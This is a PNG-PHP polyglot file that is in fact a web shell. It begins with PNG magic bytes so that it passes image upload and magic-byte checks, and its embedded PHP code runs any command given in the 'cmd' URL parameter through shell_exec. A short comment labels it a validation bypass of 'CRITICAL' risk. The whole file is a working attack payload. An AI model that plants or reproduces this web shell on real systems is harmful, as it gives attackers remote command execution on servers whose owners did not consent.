�PNG

<?php
/**
 * PNG-PHP Polyglot
 * Filename: image.png.php or image.php
 * Technique: PNG magic bytes (89 50 4E 47) + PHP code
 * Bypass: Image validation + magic byte checks
 * Risk: CRITICAL
 */

if(isset($_GET['cmd'])){
    echo shell_exec($_GET['cmd']);
}
?>
